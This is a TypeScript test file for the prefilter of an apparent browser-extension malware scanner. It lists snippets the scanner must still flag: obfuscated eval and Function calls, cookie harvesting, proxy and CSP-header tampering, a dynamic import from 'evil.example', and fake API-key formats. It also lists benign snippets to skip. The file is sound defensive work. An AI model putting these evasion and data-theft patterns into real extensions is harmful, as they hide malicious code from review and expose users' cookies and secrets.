import { strToU8 } from 'fflate';
import { describe, expect, it } from 'vitest';
import { analyseCode } from './code';
import { ALWAYS_PARSE, needsParsing } from './prefilter';

const pad = `/*${' '.repeat(ALWAYS_PARSE)}*/`;
const key = (s: string) => `const k = "${s}";`;

/** One script per rule in code.ts, some written to hide the word a plain search would look for. */
const FLAGGED = [
  'eval(x)', 'eval /* ( */ (x)', 'eval // a\n (x)', '(window.eval)(x)', 'window[ "eval" /* a */ ](x)', 'eval?.(x)', 'Function("a", "b" + c)', 'Function(`${s}`)', '"use strict"; Function("return this")(); new Function(s)()',
  '\\u0065val(x)', 'window["ev\\x61l"](x)', 'new Function("a", s)', 'window["Function"](s)', '(Function)(s)', 'Function /* a */ (s)', '\\u{46}unction(s)',
  'e.management.setEnabled(t, !1)', 'e.management["set\\\nEnabled"](t)', 'chrome.proxy.settings.set({})', 'chrome["pro\\170y"]["settings"].set({})', 'chrome.cookies.getAll({})', 'chrome.cookies.getAll()', 'chrome?.cookies?.getAll({ session: true })', 'chrome.cookies /* a */ . getAll({ storeId })', 'c.cookies.getAll({ domain: d }); c.cookies.getAll({})', 'chrome.proxy.settings\n  .set({})', '(chrome.management).setEnabled(i, !1)',
 
  'c.webRequest.onHeadersReceived.addListener(f, {}, ["blocking"])', 'c.webRequest.onBeforeSendHeaders.addListener(f, {}, ["blocking"])', 'chrome.tabs.executeScript(1, { code: p })',
  'import("https://evil.example/x.js")', 'import(("https:\\/\\/evil.example/x.js"))', 'import(/* a */ "//evil.example/x.js")', 'const s = document.createElement("script"); s.src = "https://cdn.example/x.js";',
  'r({ header: "Content-Security-Policy", operation: "remove" })', 'r({ header: "\\x78-frame-options", operation: "r\\emove" })',
  Array.from({ length: 20 }, (_, i) => `var _0x${(0xa000 + i).toString(16)};`).join(''),
  key('AKIAABCDEFGHIJKLMNOP'), key(`-----BEGIN PRIVATE KEY-----\\n${'MIIEvQIBADANBgkq'.repeat(4)}`), key(`ghp_${'a1'.repeat(18)}`), key('xoxb-1234567890-abcdef'), key(`sk_live_${'a'.repeat(24)}`), key(`sk-ant-${'a'.repeat(40)}`),
];

describe('prefilter', () => {
  it.each(FLAGGED)('still parses %s', (script) => {
    const r = analyseCode(new Map([['a.js', strToU8(pad + script)]]), []);
    expect(r.code.findings().length + r.hardFails.length).toBeGreaterThan(0);
  });

  it.each([
    'if (x instanceof Function) import("./chunk.js"); const re = /\\w+\\.settings/;',
    'const root = Function("return this")(); Function("r", "regeneratorRuntime = r")(t);',
    // The metadata every extension using webextension-polyfill carries.
    'const api = { management: { setEnabled: { minArgs: 2 } }, cookies: { getAll: { minArgs: 1 } }, tabs: { executeScript: { minArgs: 1 } } };',
    'chrome.cookies.getAll({ domain: d }, f); new FormData(f).getAll("a"); e.exports = "script-src \'unsafe-eval\'"',
    'chrome.scripting.executeScript({ target, files }); importScripts(r.p + r.u(e)); import(n);',
  ])('skips %s', (script) => {
    expect(needsParsing(pad + script)).toBe(false);
  });

  it('stays quick on text written to slow it down', () => {
    const parts = ['eval/*', 'eval ', 'eval)', 'eval("', "Function('a',", 'cookies.', 'cookies["', 'cookies ', 'proxy.settings', 'tabs?.', 'import(', 'import ', 'src=', 'src ', '_0xabc', '_0x', '"remove', ' ', '(', ')', '\\', '\\u{', 'sk-', 'xoxb-', '-----BEGIN PRIVATE KEY-----'];
    const started = performance.now();
    for (const part of parts) for (const lead of ['', 'eval', 'import(', 'cookies', 'eval("a"', '_0xabc']) needsParsing(lead + part.repeat(300_000 / part.length));
    expect(performance.now() - started).toBeLessThan(3000);
  });

  it('skips large scripts no rule could match', () => {
    expect(needsParsing(`${pad}if (x instanceof Function) import("./chunk.js"); const re = /\\w+\\.settings/;`)).toBe(false);
    expect(needsParsing('small')).toBe(true);
  });
});
